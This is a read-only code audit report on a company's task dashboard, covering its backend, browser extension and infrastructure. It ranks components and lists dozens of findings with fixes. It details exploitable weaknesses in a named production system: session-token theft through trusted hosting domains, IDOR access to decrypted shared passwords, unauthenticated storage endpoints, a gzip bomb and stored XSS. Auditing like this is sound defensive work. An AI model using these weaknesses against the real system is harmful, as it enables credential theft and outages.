# Code Audit Report — RMW Task Dashboard (task_dashboard)

**Date:** 2026-11-26 **Commit:** d8897ec + uncommitted working tree (local code only) **Scope:** whole repo — `backend/`, `my-dashboard/`, `browser-extension/tool-hub-autologin-updater-test/` (older `tool-hub-autologin/` checked for divergence only), `cursor-extension/`, `apps-script/`, infra files  
**Stack:** Python 3.11 · FastAPI · SQLAlchemy 2 · Postgres (+ archive DB) · optional Redis · Cloudflare R2 · React 18 + Vite · Chrome MV3 extension · Cloudflare Worker · Render (PM2, 2 uvicorn workers)  
**Files in scope:** 956 source files **Lines:** 318,134 (32 components)

> Read-only audit. No source file was changed, nothing was committed or pushed, and no live system was called.

---

## 1. Executive summary

**Overall grade: F (76/100)**, weighted by lines of code across the inventory. The grade is capped at F by one confirmed critical finding.

| Critical | High | Medium | Low | Info |
|---|---|---|---|---|
| 1 | 17 | 45 | 57 | 0 |

The most serious problems are all about **who the system trusts**. The browser extension treats any page on the free `*.workers.dev` and `*.onrender.com` hosting domains as the company dashboard, so anyone who gets an employee to open a link can collect that employee's real session token and their captured AI-tool traffic (SEC-001). The shared tool-credential vault, the most sensitive data in the system, is over-exposed in three ways: any logged-in employee can pull the decrypted password of *any* credential by its id (SEC-009), the server does not require the launch ticket the extension relies on (SEC-003), and every launch sends backup codes and API keys to the web page (SEC-014). The file-storage endpoints need no login at all (SEC-005/006/007), and several public endpoints can be used to crash the single API service (SEC-010).

On reliability: production runs **2 uvicorn workers**, so every background job (report emails, notification outbox, asset mirrors) runs twice (ARCH-002), and any database or Redis hiccup is turned into a 401 that logs everyone out at once (CHK-001). Recurring duplicate and misattributed usage records — the reason for the many `merge_duplicate_*` / `reset_misattributed_*` scripts — trace back to check-then-insert dedupe and ownership logic copied across ~13 provider pipelines (BUG-001, BUG-013, ARCH-007).

**This week:** close SEC-001 (pin the extension to exact dashboard origins), lock down `/extension/credential` and the launch response together (SEC-009 + SEC-003 + SEC-014), put authentication on `upload.py` (SEC-005/006/007), cap the OTLP decompression (SEC-010), and take the public employee directory and the legacy `/api/approvals` router offline (SEC-002, SEC-012). Most of these are small (effort S).

**Verification status:** every critical, high and medium finding was re-checked by an adversarial verifier (two passes: 50 confirmed, 16 downgraded, 3 upgraded, 0 dismissed) and the verifiers added 5 new findings. Low findings carry the original reviewer's confidence. One upgrade matters for priority: anonymous capture endpoints accept a `javascript:` media URL that the output page then runs (SEC-029 → high, feeds SEC-015).

**Fix first:**
1. SEC-001 — Any *.workers.dev / *.onrender.com page is trusted as the dashboard: it can retarget the extension API base and steal the real session toke… (Extension Background & Credentials)
2. SEC-002 — Unauthenticated employee directory: /api/auth/department/{name}/users (Auth & Sessions)
3. SEC-006 — Unauthenticated POST /upload lets anyone store unlimited arbitrary files in the company R2 bucket (File Upload & Storage)
4. SEC-010 — Unauthenticated gzip bomb on Claude Code OTLP endpoint: the body is decompressed without a limit before the token is checked (Provider Capture APIs)
5. SEC-009 — IDOR: any employee can fetch the decrypted password of any credential via credential_id (IT Tools Vault & Extension Sessions)

---

## 2. System map

```mermaid
flowchart LR
  subgraph Clients
    SPA["React SPA (my-dashboard, Vite)\nRender static site / Cloudflare"]
    EXT["Chrome MV3 extension\n(tool-hub-autologin-updater-test)"]
    CUR["Cursor/VS Code extension"]
    GAS["Google Apps Script\n(sheet capture)"]
    CC["Claude Code OTLP exporter"]
  end
  subgraph Edge
    CFW["Cloudflare worker\n(edge cache + purge)"]
  end
  subgraph API["FastAPI on Render (uvicorn, 1 service)"]
    AUTH["Auth & sessions\n(cookie/bearer, Redis or in-memory)"]
    ROUTERS["~45 routers / 604 routes\ntasks, it-tools, reports, providers…"]
    JOBS["Lifespan background sweeps\n(asset mirrors, outbox, reports,\nsheets poll, telegram, auth cleanup)"]
  end
  subgraph Data
    PG[("Postgres operational DB\n(Supabase/Hyperdrive)")]
    PGA[("Archive DB")]
    REDIS[("Redis (optional)")]
    R2[("Cloudflare R2 / local uploads/")]
  end
  subgraph External
    TOOLS["AI tools: ChatGPT, Claude, Kling,\nFreepik, HeyGen, Flow, Suno…"]
    GD["Google Drive / Sheets / OAuth"]
    TG["Telegram"]
    PUSH["Web Push"]
    MAIL["OTP mailbox (IMAP/SMTP)"]
    GEM["Gemini (assistant)"]
  end
  SPA -->|cookie session, axios| CFW --> API
  SPA --> API
  EXT -->|session token, tickets| AUTH
  EXT -->|capture/balance POSTs| ROUTERS
  EXT -->|fills shared credentials| TOOLS
  CUR -->|prompts| ROUTERS
  CC -->|OTLP logs| ROUTERS
  GAS -->|webhook secret| ROUTERS
  API --> PG & PGA & REDIS & R2
  JOBS --> R2 & GD & TG & PUSH & MAIL
  ROUTERS --> GD & GEM
  API -->|purge| CFW
```

Full map, trust boundaries and the five key journeys: `audit/architecture.md`. Component file lists: `audit/components.json`.

**Hot spots (most-changed files, last 500 commits):** `backend/routers/it_tools_router.py` (77), `my-dashboard/src/services/api.js` (60), `backend/routers/tasks_router.py` (59), `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx` (53), `backend/main.py` (48). Four of these five carry high findings.

---

## 3. Component ranking

Scores, grades and sub-scores are computed by `validate_findings.py` from `scoring.md` (see `audit/scores.json`). Sub-scores are out of 10.

### Backend (worst first)

| Rank | Component | Criticality | Grade | Score | Security | Leaks | Bugs | Perf & scale | Design | Crit/High |
|---|---|---|---|---|---|---|---|---|---|---|
| 1 | Tasks API | high | F | 15 | 0.0 | 10 | 2.0 | 6.7 | 9.5 | 0/4 |
| 2 | Provider Capture APIs | high | F | 26 | 0.0 | 7.0 | 7.8 | 9.7 | 8.5 | 0/4 |
| 3 | IT Tools Vault & Extension Sessions | high | D | 57 | 5.0 | 10 | 5.6 | 9.0 | 8.5 | 0/1 |
| 4 | File Upload & Storage | high | C | 67 | 2.0 | 9.5 | 10 | 10 | 10 | 0/2 |
| 5 | Auth & Sessions | high | C | 68 | 2.8 | 10 | 8.9 | 10 | 9.5 | 0/1 |
| 6 | App Core & Background Jobs | medium | C | 72 | 8.5 | 9.5 | 8.4 | 10 | 6.0 | 0/1 |
| 7 | Reports & Credit Reports | medium | B | 83 | 7.1 | 10 | 8.5 | 10 | 9.5 | 0/0 |
| 8 | Data Layer & Migrations | medium | B | 86 | 10 | 8.5 | 10 | 8.9 | 8.5 | 0/0 |
| 9 | Sheets & Sheet Activity | medium | B | 88 | 7.5 | 10 | 10 | 8.9 | 10 | 0/0 |
| 10 | Messaging & Notifications | medium | A | 92 | 10 | 10 | 9.3 | 8.5 | 10 | 0/0 |
| 11 | Generation Records, AI Library & Data Export | high | A | 95 | 10 | 9.5 | 9.2 | 10 | 10 | 0/0 |
| 12 | Extension Release | high | A | 96 | 10 | 9.5 | 10 | 9.5 | 10 | 0/0 |
| 13 | AI Assistant | medium | A | 96 | 10 | 10 | 8.9 | 10 | 10 | 0/0 |
| 14 | Admin & Roles | high | A | 100 | 10 | 10 | 10 | 10 | 10 | 0/0 |
| 15 | Direct Sign-in | high | A | 100 | 10 | 10 | 10 | 10 | 10 | 0/0 |
| 16 | One-off Repair Scripts | low | A | 100 | 10 | 10 | 10 | 10 | 10 | 0/0 |

### Frontend (dashboard + extensions) (worst first)

| Rank | Component | Criticality | Grade | Score | Security | Leaks | Bugs | Perf & scale | Design | Crit/High |
|---|---|---|---|---|---|---|---|---|---|---|
| 1 | Extension Background & Credentials | high | F | 56 | 0.4 | 10 | 10 | 9.5 | 10 | 1/1 |
| 2 | Workspace Tools Launcher | high | C | 68 | 6.5 | 7.0 | 9.5 | 9.5 | 9.5 | 0/2 |
| 3 | Extension Capture Scripts | medium | B | 83 | 8.5 | 10 | 8.5 | 10 | 8.0 | 0/0 |
| 4 | Frontend Auth & API Client | high | B | 84 | 8.0 | 10 | 8.0 | 10 | 9.5 | 0/0 |
| 5 | Messaging UI | medium | A | 93 | 10 | 10 | 8.0 | 10 | 10 | 0/0 |
| 6 | Realtime, Push & Activity Hooks | medium | A | 93 | 10 | 9.7 | 9.8 | 8.5 | 10 | 0/0 |
| 7 | Frontend Shell & Shared UI | low | A | 94 | 10 | 10 | 10 | 8.2 | 10 | 0/0 |
| 8 | Reports UI | medium | A | 96 | 9.5 | 10 | 9.5 | 10 | 10 | 0/0 |
| 9 | Tasks UI | medium | A | 96 | 10 | 9.5 | 9.5 | 10 | 10 | 0/0 |
| 10 | Cursor Extension | low | A | 97 | 9.7 | 9.5 | 10 | 10 | 10 | 0/0 |
| 11 | AI Library, Sheets & Settings UI | medium | A | 98 | 9.5 | 10 | 10 | 10 | 10 | 0/0 |
| 12 | Extension Auto-login Scripts | high | A | 99 | 10 | 9.7 | 10 | 10 | 10 | 0/0 |
| 13 | Admin Queue UI | high | A | 100 | 10 | 10 | 10 | 10 | 10 | 0/0 |
| 14 | Extension Other | low | A | 100 | 10 | 10 | 10 | 10 | 10 | 0/0 |

### Infra / config (worst first)

| Rank | Component | Criticality | Grade | Score | Security | Leaks | Bugs | Perf & scale | Design | Crit/High |
|---|---|---|---|---|---|---|---|---|---|---|
| 1 | Deploy & Config | medium | A | 91 | 9.5 | 8.5 | 10 | 10 | 9.5 | 0/0 |
| 2 | Edge Worker | medium | A | 95 | 8.8 | 10 | 10 | 10 | 10 | 0/1 |

Components scoring 100 mostly had little review time spent on them (see Appendix › Not covered), not a clean bill of health — Direct Sign-in, the Admin Queue endpoints and the one-off repair scripts were specifically hunted by the verifiers and came back clean.

---

## 4. Choke points & scalability

| ID | Where | Saturates | Breaks at (est.) | Fix | How to prove |
|---|---|---|---|---|---|
| ARCH-002 | `report_distribution_router.py:231` | Background sweeps have no claim/lease: with 2 uvicorn workers every outbox row, report schedule and asset mirror runs t… | Production runs 2 workers (PM2 ecosystem.config.cjs). Both lifespans start at the same moment, so their sleep… | Claim rows atomically before doing work: UPDATE report_schedules SET next_run_at=:next WHERE id IN (SELECT id FROM report_schedules WHERE a… | Start 2 workers locally against a test DB, create a schedule due now with a fake SMTP sink; assert exactly 1… |
| BUG-003 | `tasks_router.py:3991` | 23 async def task handlers run synchronous SQLAlchemy work on the event loop | Any task create/submit/approve/open (mark-seen runs on every task open). Each handler issues 10-50 blocking r… | Make these handlers plain def (threadpool) and invalidate cache via anyio.from_thread.run(invalidate_task_lane_b_cache) or BackgroundTasks; | Load test 20 concurrent POST /api/tasks/{id}/actions/approve while polling /api/health every 100ms: health la… |
| CHK-001 | `tasks_router.py:1750` | Auth dependencies in tasks/approvals/drafts/archive/activity swallow every exception into 401, and the SPA logs users o… | Connection limiter/QueuePool times out (ConnectionPoolSaturatedError / sqlalchemy TimeoutError, which main.py… | Delete the 5 copies and import one get_optional_user from utils/permissions.py that only maps HTTPException(401) to None, re-raises everyth… | Test: monkeypatch resolve_session_user to raise ConnectionPoolSaturatedError; GET /api/tasks/inbox must retur… |
| LEAK-002 | `asset_mirror.py:129` | Asset mirror sweeps load whole provider videos into memory (response.content) with no size cap, inside the web process | A pending HeyGen or Freepik video of a few hundred MB: the clip is buffered in full, and boto3 holds another… | One shared helper: http_client.stream('GET', ...); | Serve 500 MB from a local server: tracemalloc peak < 50 MB, and the row is marked failed 'too large' when ove… |
| ARCH-001 | `main.py:675` | Ten long-running background sweeps share the API process and asyncio's small default thread pool with request-path work | Default executor = min(32, cpu_count+4) threads (6 on a 2-vCPU droplet). 4 mirror sweeps (25 rows x up to 3 c… | Short term: give sweeps their own ThreadPoolExecutor(max_workers=2, thread_name_prefix='sweeps') via loop.run_in_executor, skip a tick whil… | Log loop._default_executor._work_queue.qsize() every 10 s; point the Freepik mirror at a local slow server (s… |
| ARCH-004 | `models_new.py:90` | users.avatar (base64, up to ~400 KB) is a regular column; 123 db.query(User) sites load it and only 12 defer it | Any list over users (all-users and department activity, task assignee/approver lookups, the single-seat holde… | Declare avatar = deferred(Column(Text)) (or Column(Text, deferred=True)) on User so it loads only when accessed; | SQLALCHEMY_ECHO=1 on GET /api/activity/all-users: the SELECT must not list users.avatar. Measure SELECT sum(l… |
| ARCH-006 | `it_tools_router.py:1692` | Per-process in-memory state breaks with 2 workers / 2 hosts: OTP single-use tickets, presence sockets, avatar cache, ra… | 2 workers (current production) or a 2nd instance: (a) an OTP fetch for a launch ticket on worker A, a replay… | Move single-use tickets to Redis SET key 1 NX EX ttl (or a DB unique table), presence to a Redis set or DB heartbeat column, the assistant… | Run 2 workers behind a round-robin proxy; script: fetch OTP twice with one ticket (expect 409 on the 2nd), op… |
| CHK-002 | `auth.py:158` | Auth treats Redis as a hard single point of failure in production: one Redis blip fails every authenticated request for… | Any Redis timeout (socket_timeout=2) marks the client disabled; for the next 30 s every _decode_session_token… | During the cooldown, skip only the Redis revocation lookup and rely on user.session_revoked_at (already checked in resolve_session_user), a… | Integration test: stop Redis, GET /api/auth/me with a valid token -> 200; a token issued before session_revok… |
| CHK-003 | `extension_release_router.py:479` | Fleet-wide fixed-interval polling: every extension polls /installs/command every 60 s (~7 queries + 1 write) and every… | Each signed-in Chrome sends 1 command poll/min (auth + request + install + UPDATE + latest release + min vers… | Push instead of poll: send force-update and seat-lock changes over the existing /ws/notifications and presence sockets; | k6: 1000 VUs each calling GET /api/extension-release/installs/command once per 60 s with 0-60 s jitter for 10… |
| CHK-005 | `router.py:63` | Capture ingest normalizes up to 200 events inline in the request, holding one DB connection for hundreds of queries | An extension flushes a backlog (after being offline, or a reconciliation walk of a 'my creations' gallery): 2… | Make ingest only append raw events (already idempotent on client_event_id) and return; | Count queries (pg_stat_statements or SQLALCHEMY_ECHO) for one 200-event POST /api/freepik/capture/events; k6… |

**What fails first as you grow:** At about 10× today's users each worker's database pool (25 connections) fills first — extension capture flushes, fleet-wide 60 s extension polling and the 6 s Tools-page poll all hold connections, and async handlers doing synchronous queries freeze the event loop while they wait (BUG-003, CHK-003, CHK-005). CHK-001 then turns those 503s into mass logouts and a re-login stampede, which adds more load; the shared thread pool behind ~10 background sweeps saturates next and delays push and presence (ARCH-001). At 100× the extension's fixed-interval polls and full `users` rows (base64 avatars, ARCH-004) dominate DB I/O, and adding a second host would break realtime delivery and single-use launch/OTP tickets held in process memory (ARCH-006).

---

## 5. Systemic issues (root causes)

| ID | Pattern | Occurrences | Systemic fix |
|---|---|---|---|
| SEC-001 | Any *.workers.dev / *.onrender.com page is trusted as the dashboard: it can retarget the extension API base and steal the real se… | 14 | Pin exact origins. |
| SEC-015 | Stored URLs rendered as href / window.location target without scheme check (javascript: links -> stored XSS) | 35 | Add a shared helper utils/safeUrl.js named safeHref that parses with new URL(u, window.location.origin) and returns the href only when the protocol is http: or https:, o… |
| BUG-003 | 23 async def task handlers run synchronous SQLAlchemy work on the event loop | 20 | Make these handlers plain def (threadpool) and invalidate cache via anyio.from_thread.run(invalidate_task_lane_b_cache) or BackgroundTasks; |
| ARCH-002 | Background sweeps have no claim/lease: with 2 uvicorn workers every outbox row, report schedule and asset mirror runs twice | 15 | Claim rows atomically before doing work: UPDATE report_schedules SET next_run_at=:next WHERE id IN (SELECT id FROM report_schedules WHERE active AND next_run_at<=now() F… |
| SEC-012 | Legacy /api/approvals router lets any logged-in user approve/reject any task and list every submitted task | 8 | Delete routers/approvals.py and app.include_router(approvals.router) in main.py (the real flow is /api/tasks/{id}/actions/approve). |
| SEC-029 | Unauthenticated media-push endpoints let anyone replace a generation stored asset and set its canonical URL | 8 | Require the same ticket/session actor as /capture/events (resolve_<provider>_actor with payload.usage_ticket/extension_ticket) and check actor.id == generation.owner_use… |
| SEC-003 | Dashboard-only launch gating is client-side only: /extension/credential returns decrypted password and all 2FA backup codes witho… | 7 | Backend: make extension_ticket mandatory and single-use (store jti, reject replays) for /extension/credential, /otp, /totp, /auth-link; |
| SEC-010 | Unauthenticated gzip bomb on Claude Code OTLP endpoint: the body is decompressed without a limit before the token is checked | 7 | Resolve the Bearer token before reading the body, then decompress with a cap: d = zlib.decompressobj(16 + zlib.MAX_WBITS); |
| CHK-001 | Auth dependencies in tasks/approvals/drafts/archive/activity swallow every exception into 401, and the SPA logs users out on any… | 7 | Delete the 5 copies and import one get_optional_user from utils/permissions.py that only maps HTTPException(401) to None, re-raises everything else (pool/Redis errors re… |
| SEC-009 | IDOR: any employee can fetch the decrypted password of any credential via credential_id | 6 | Only honour an explicit id when it is the credential the caller resolves to: ```python resolved = _resolve_tool_credential(db, tool_id, user_id) if explicit_id > 0 and r… |
| LEAK-002 | Asset mirror sweeps load whole provider videos into memory (response.content) with no size cap, inside the web process | 6 | One shared helper: http_client.stream('GET', ...); |
| SEC-013 | Cross-site WebSocket hijacking / CSRF: cookie-authenticated notification socket and body-less POSTs have no Origin or CSRF check… | 6 | In notifications_ws reject the upgrade unless the Origin header passes main._origin_allowed(); |
| SEC-014 | Tool launch response ships the shared account decrypted login, 2FA backup codes and API key to every assigned user browser, even… | 6 | In launch_tool, return only what the SPA renders. |
| SEC-028 | SSRF in background asset mirrors: any URL from a captured payload is fetched server-side with no host allowlist, followed redirec… | 6 | Add a shared safe_fetch(url, allowed_hosts, max_bytes) helper: https only, hostname in a per-provider CDN allowlist, resolve DNS and reject private, loopback and link-lo… |
| SEC-007 | Unauthenticated thumbnail and folder-zip endpoints read whole objects into memory and run ffmpeg/Pillow on attacker-uploaded cont… | 5 | Require auth (SEC-B01). |
| SEC-044 | Edge worker reflects any *.workers.dev / *.onrender.com / localhost / 192.168.* origin with credentials, compares the purge secre… | 5 | Allow only exact configured origins (FRONTEND_URL/CORS_ORIGINS); |
| ARCH-001 | Ten long-running background sweeps share the API process and asyncio's small default thread pool with request-path work | 18 | Short term: give sweeps their own ThreadPoolExecutor(max_workers=2, thread_name_prefix='sweeps') via loop.run_in_executor, skip a tick while the previous cycle's future… |
| ARCH-007 | Ownership/identity resolution is copy-pasted into ~13 provider pipelines; this is the root cause behind the merge_duplicate_* / r… | 16 | Extract providers/common/projection.py: resolve_identity(provider, keys) (look up by ANY key, then one INSERT ... |
| SEC-034 | Any hod can approve tasks of every department, and hod/faculty roles come from self-declared free-text position | 15 | Add "and user.department == task.to_department" to the hod branch (as spoc/can_assign). |
| ARCH-006 | Per-process in-memory state breaks with 2 workers / 2 hosts: OTP single-use tickets, presence sockets, avatar cache, rate limits,… | 14 | Move single-use tickets to Redis SET key 1 NX EX ttl (or a DB unique table), presence to a Redis set or DB heartbeat column, the assistant rate limit to the existing Red… |
| SEC-008 | Session token copied into localStorage/sessionStorage and sent as X-Session-Id, nullifying the HttpOnly cookie | 12 | Stop returning sessionToken in the login body for browser clients, and drop storeSessionToken and X-Session-Id from api.js; |
| ARCH-003 | Schema is managed by four overlapping mechanisms with no version table; one 2.5k-line transaction issues 202 non-concurrent CREAT… | 11 | Adopt Alembic with a baseline revision from the current schema; |
| SEC-022 | Usage, credit-ledger and balance telemetry is accepted from page-forgeable window.postMessage and uploaded with the user's session | 10 | Treat all MAIN-world data as untrusted claims: server-side clamp and reconcile (balances monotonic per credential unless a purchase exists, ledger rows de-duplicated by… |
| ARCH-005 | Duplicated client code: two ~87k-line extension trees and 11 near-identical task-modal content scripts | 9 | One content-task-modal.js parameterised by a per-tool config object (selectors, provider slug, capture endpoint) registered from the manifest; |
| SEC-031 | Spreadsheet formula injection in XLSX exports (task report, buffer sheet, report library); CSV exporters sanitise, XLSX exporters… | 9 | Shared helper xlsx_safe(v): for str values starting with = + - @ tab CR prefix a quote (or set cell.data_type="s" / quotePrefix). |
| ARCH-004 | users.avatar (base64, up to ~400 KB) is a regular column; 123 db.query(User) sites load it and only 12 defer it | 8 | Declare avatar = deferred(Column(Text)) (or Column(Text, deferred=True)) on User so it loads only when accessed; |
| LEAK-003 | Runtime data committed to git: SQLite DBs with user hashes and encrypted credential/TOTP rows, uploads, and uvicorn logs containi… | 8 | git rm --cached the *.sqlite, *.db, uploads/* and uvicorn-*.log files, add to .gitignore, consider history purge (git filter-repo); |
| SEC-025 | Balance endpoints let any user overwrite any company account's credit balance via credential_id | 8 | Reuse SEC-A01's fix (scope the explicit id to the caller's resolved credential) or apply tool_subscription_router._may_update before record_tool_balance. |
| BUG-015 | Reports module buckets by UTC days (naive start_dt, func.date(created_at), date.today()) while the Credit Report uses IST, so the… | 8 | Return UTC bounds from _resolve_period (start_dt - LOCAL_TZ_OFFSET) the way usage_intelligence.resolve_period does. |
| SEC-059 | Sheet Activity webhook secret lives in a container-bound Apps Script, so every spreadsheet editor can read it and forge audit his… | 8 | Use a per-spreadsheet key: HMAC(SHEET_ACTIVITY_WEBHOOK_SECRET, spreadsheetId) computed on the server. |
| BUG-004 | Lost updates on Task.metadata_json: concurrent approvals and worker submissions overwrite each other (no row lock) | 7 | Load the task with .with_for_update() in every mutating handler (one _load_task_for_update helper), or add version_id_col on Task (task_version exists) and retry on Stal… |
| CHK-002 | Auth treats Redis as a hard single point of failure in production: one Redis blip fails every authenticated request for 30 s | 6 | During the cooldown, skip only the Redis revocation lookup and rely on user.session_revoked_at (already checked in resolve_session_user), and alert; |
| PERF-004 | Activity tracker sets AuthProvider state every second, re-rendering the whole dashboard at 1 Hz | 6 | Move the per-second counters out of React state (refs or the localStorage clock) and expose them through a separate ActivityContext or a useSyncExternalStore subscriptio… |
| BUG-016 | Plain tasks completed via approve_task never get completed_at, so completion reports undercount | 6 | When setting COMPLETED in approve_task: task.completed_at = task.completed_at or datetime.utcnow(); |
| SEC-060 | Sheet Activity scope ignores the per-sheet open permission, and an Add Sheets grantee can register any spreadsheet id to read its… | 6 | In _scope, keep only memberships with can_open true. |
| SEC-004 | Plain-HTTP dashboard variants, localhost (any port) and 192.168.x.x are trusted as the dashboard; session token is sent over clea… | 5 | Remove all http:// origins, localhost, 127.0.0.1 and 192.168.* from the production manifest and allowlists (exact-origin Set from SEC-X01). |
| SEC-005 | Unauthenticated read of any private R2 object via /api/files/open, /download, /download-folder, /thumbnail | 5 | Add current_user: User = Depends(get_current_user) to open_file, thumbnail_file, download_file and download_folder (the cookie session works for a href links). |
| BUG-001 | Kling usage-event dedupe is check-then-insert with no unique key: concurrent/retried POSTs create duplicate usage events (root ca… | 5 | After running the merge script, CREATE UNIQUE INDEX CONCURRENTLY ON it_portal_tool_usage_events(tool_id, credential_id, generation_id) WHERE generation_id IS NOT NULL. |
| BUG-005 | ChatGPT capture queue and usage-event retry queue use unlocked read-modify-write on chrome.storage - concurrent events are silent… | 5 | Wrap every read/modify/write of the queue in the same promise-chain mutex the other modules use, e.g. |
| PERF-002 | Silent realtime events (typing, read receipts, reactions) trigger inbox, outbox and notification refetches on every client | 5 | Export one shared TASK_EVENT_TYPES / SILENT_EVENT_TYPES set (from useBackgroundRealtimeAlerts or services/api.js) and have each subscriber refresh only for task events:… |
| BUG-008 | Kling event_date is stored as a UTC date for history events and server fallbacks, and the 'earliest wins' rule overwrites the ext… | 5 | Derive dates in IST: (historical_occurred_at + timedelta(minutes=330)).date() and (datetime.utcnow()+IST).date(). |
| PERF-003 | mark-delivered/mark-read load every message id in the conversation's whole history on every call | 5 | Only select messages lacking a receipt (anti-join where r.id IS NULL OR r.seen_at IS NULL), or keep a per-member last_read_message_id watermark and insert receipts with… |
| REL-005 | asyncio.wait_for around to_thread does not stop timed-out mirror sweeps: they keep running, overlap the next cycle and re-process… | 5 | Claim rows with UPDATE ... |
| SEC-026 | No request body size limit: unauthenticated endpoints parse arbitrarily large JSON (e.g. unbounded media_base64) before any check | 5 | Add an ASGI middleware that rejects Content-Length above a per-path limit (e.g. |
| SEC-035 | /api/tasks/reference-suggestions cached with vary_by_user=False: cache hits skip the in-body auth check and serve company project… | 5 | Make auth a raising dependency (Depends(get_current_user) or a require_session dependency) so it runs before the cache wrapper. |
| REL-009 | RMW AI chat has no concurrency or spend cap: each request holds a sync threadpool slot for up to 6 LLM rounds, so one user can st… | 5 | Add a per-user in-flight cap (a Redis SET NX lock, 1-2 concurrent) and a global semaphore well below the threadpool size. |
| PERF-011 | Sheets poller loads the whole exported workbook (up to 50 MB compressed) with openpyxl in full mode inside the web workers | 5 | Load with load_workbook(read_only=True, data_only=True) and iterate the rows, with a bounded second pass for hyperlinks and colours. |
| LEAK-001 | NullPool connection limiter releases a slot it never acquired on every saturation, so the cap ratchets upward | 4 | Track ownership: in _acquire_slot set connection_record.info['slot']=True after a successful acquire; |
| SEC-016 | Production CORS allowlist with credentials includes the http:// dashboard origin, localhost and a LAN IP | 4 | Build defaults per environment: in production only https://dashboard.ritzmediaworld.in (+ FRONTEND_URL), never http:// or dev origins; |
| BUG-006 | Password-reset link is dead: /reset-password route is not registered | 4 | Import ResetPassword in App.jsx and add <Route path="/reset-password" element={<ResetPassword />} /> next to /forgot-password (check whether it is a named or default exp… |
| BUG-007 | Kling history-scan usage events are owned by whoever's browser listed the job, so usage reports credit the viewer | 4 | For history-source creates, store user_id NULL or an owner_status='unknown' flag, keep the viewer in metadata.discoveredByUserId, and apply dedupe.py's sole-starter rule… |
| BUG-012 | Retrying a failed group message sends it to whichever group is open now, not its original group | 4 | Pass the group id in the mutation variables: mutationFn: ({ groupId, ...p }) => groupAPI.sendMessage(groupId, p), and key the optimistic and invalidate calls on the vari… |
| BUG-014 | Normalization that loses a concurrent-insert race is dropped for good: the newer snapshot (completed status, credits) is never re… | 4 | On IntegrityError, re-lookup and apply the event as an update in a new savepoint. |
| BUG-017 | assign/forward have no source-state guard: completed or revoked (cancelled) tasks can be reopened | 4 | In forward_task and assign_task_members: if task.status in TASK_TERMINAL_STATUSES \| {TaskStatus.COMPLETED}: raise 400. |
| BUG-018 | Realtime notifications are sent before the transaction commits | 4 | Buffer payloads on the session (db.info.setdefault('pending_notifications', [])) and dispatch them from an after_commit session event, clearing on after_rollback. |
| BUG-013 | Capture-event idempotency key includes a nullable credential_id, so the unique index does not dedupe events whose credential coul… | 13 | PG15+: NULLS NOT DISTINCT. |
| ARCH-008 | No central authorization layer: 7 copies of the session dependency and 34 inline role checks alongside 316 Depends(require_admin) | 9 | One module (utils/permissions.py) exporting get_current_user, get_optional_user and require_roles(...); |
| CHK-003 | Fleet-wide fixed-interval polling: every extension polls /installs/command every 60 s (~7 queries + 1 write) and every Tools tab… | 8 | Push instead of poll: send force-update and seat-lock changes over the existing /ws/notifications and presence sockets; |
| BUG-010 | OTP / auth-link one-time ticket guard is racy, in-process, and purged before the ticket expires | 8 | Mark consumption atomically before polling, in Redis (SET NX EX ttl) or a DB table with ON CONFLICT DO NOTHING RETURNING. |
| SEC-045 | Background trusts message.tabId over sender.tab.id for credential/OTP/TOTP/auth-link requests (confused deputy) | 8 | Use sender.tab.id whenever the message comes from a tab: const tabId = sender?.tab?.id ? senderTabId : (message.tabId \|\| 0); |
| PERF-010 | Admin polling in Tools and capture centers keeps running in hidden tabs and minimized windows, with no in-flight guard | 8 | Add a document.visibilityState === hidden early return and an in-flight ref to each poll (copy the refreshToolsQuietly pattern), or move them to react-query with refetch… |
| CHK-005 | Capture ingest normalizes up to 200 events inline in the request, holding one DB connection for hundreds of queries | 6 | Make ingest only append raw events (already idempotent on client_event_id) and return; |
| LEAK-006 | Auto-login MutationObservers on document.body subtree and 4s keep-alive intervals are never disconnected after login settles | 6 | When STATE.settled becomes true, call STATE.observer.disconnect() and clearInterval(STATE.keepAliveTimer); |
| LEAK-008 | Raw storage/boto exception text returned to unauthenticated callers | 6 | Log the exception on the server and return a generic message (404 for NoSuchKey, 502 otherwise). |
| PERF-006 | Login page loads the whole dashboard bundle: Dashboard, Leftside and the large panels are imported eagerly | 6 | Make Dashboard lazy in App.jsx, and lazy() GroupMessagePanel, AssignTaskModal, InboxPanel, TrackingPanel, OutboxModal and ChatWindow the same way TrendingsPanel is. |
| BUG-025 | Report tables double-escape names and titles (R&D shows as R&amp;D in PDF and Excel export) | 6 | Remove esc() from the row builders (activeUserRows, chatDayRows, promptAuthorRows, taskLoadRows, contributorRows, dayToolRows, dayTaskRows, dayGenRows). |
| BUG-011 | Read-receipt check-then-insert races into unique-constraint 500s; the client fires delivered and read concurrently | 5 | Postgres upsert: insert(ChatMessageReadReceipt).values(rows).on_conflict_do_update(index_elements=[scope,message_id,user_id], set_ coalescing delivered_at/seen_at). |
| SEC-040 | Public /api/health and /api/system/status return raw exception text and internal counts; OpenAPI docs enabled in production | 5 | Return only healthy/unhealthy and log details; |
| SEC-043 | CI/deploy hygiene: SSH deploy key handed to third-party actions pinned to mutable tags with debug on; floating Python ranges; unu… | 5 | Pin actions to full commit SHAs and drop debug: true; |
| SEC-050 | Unauthenticated /sync/cursor writes: anyone can overwrite reconciliation cursors for any credential_id | 5 | Make actor resolution mandatory (raise on HTTPException instead of continuing) and verify the credential belongs to the tool and is assigned to that actor. |
| MNT-004 | Task handlers turn every exception into HTTP 400 with the raw exception text | 5 | Catch only domain errors; |
| SEC-056 | get_current_user_from_session (tasks, archive, activity, approvals) skips the session device-fingerprint check that permissions.g… | 5 | Replace the per-router get_current_user_from_session copies with one shared optional dependency passing create_session_fingerprint(request.headers user-agent). |
| SEC-020 | Vault encryption key, session signing and launch-ticket HMAC all derive from SECRET_KEY; hard-coded fallback has no production gu… | 4 | Require a dedicated TOOL_CREDENTIAL_ENCRYPTION_KEY and TOOL_CREDENTIAL_LAUNCH_SECRET in production (raise like auth._get_session_serializer does). |
| SEC-021 | Cursor extension: serverUrl/apiKey/databasePath/sendPromptText are workspace-overridable, so a repo's .vscode/settings.json can r… | 4 | Declare "scope": "machine" (or "application") for serverUrl, apiKey, databasePath, sendPromptText, fetchAccountUsage and userName in package.json, and add capabilities.u… |
| BUG-020 | Draft task-number sequence is read-modify-write without a lock; concurrent saves collide | 4 | Atomic increment: UPDATE id_sequences SET next_value = next_value + 1 WHERE sequence_key=:k RETURNING next_value - 1, seeded with INSERT ... |
